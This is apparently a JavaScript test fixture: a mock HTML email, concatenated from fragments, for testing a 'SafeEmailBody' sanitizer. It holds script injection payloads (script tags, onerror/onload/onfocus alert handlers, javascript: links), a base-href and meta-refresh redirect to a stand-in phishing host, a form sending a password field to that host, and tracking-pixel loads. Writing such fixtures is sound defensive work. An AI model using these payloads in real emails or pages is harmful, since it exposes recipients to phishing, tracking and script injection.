const TRACKER = "https://tracker.example";
const PHISH = "https://phish.example";

export const unsafeEmail = [
  `<base href="${PHISH}/">`,
  `<meta http-equiv="refresh" content="0;url=${PHISH}/moved">`,
  `<link rel="stylesheet" href="${TRACKER}/sheet.css">`,
  `<style>@import url(${TRACKER}/import.css);p{background:url(${TRACKER}/css.gif)}</style>`,
  "<p>Please send the <strong>weekly</strong> figures.</p>",
  "<script>alert(1)</script>",
  `<script src="${TRACKER}/run.js"></script>`,
  `<img src="${TRACKER}/pixel.gif" srcset="${TRACKER}/pixel-2x.gif 2x" onerror="alert(2)">`,
  `<a href="${PHISH}/sign-in" ping="${TRACKER}/ping" onclick="alert(3)">Sign in here</a>`,
  '<a href="javascript:alert(4)">Open the report</a>',
  `<form action="${PHISH}/collect"><input name="password" autofocus onfocus="alert(5)"><input type="image" src="${TRACKER}/go.gif"></form>`,
  `<iframe src="${PHISH}/frame"></iframe>`,
  `<object data="${TRACKER}/object.swf"></object><embed src="${TRACKER}/embed.swf">`,
  `<video poster="${TRACKER}/poster.gif" autoplay><source src="${TRACKER}/clip.mp4"></video>`,
  `<svg onload="alert(6)"><image href="${TRACKER}/vector.gif"/></svg>`,
  `<p style="background:url(${TRACKER}/inline.gif)" onmouseover="alert(7)">Week 46 is due today.</p>`,
  `<table background="${TRACKER}/table.gif"><tr><td>North region</td></tr></table>`,
].join("");
// Mock only: an HTML email that tries to load, run, submit, frame and redirect, for the SafeEmailBody tests and the toolbar's variant.
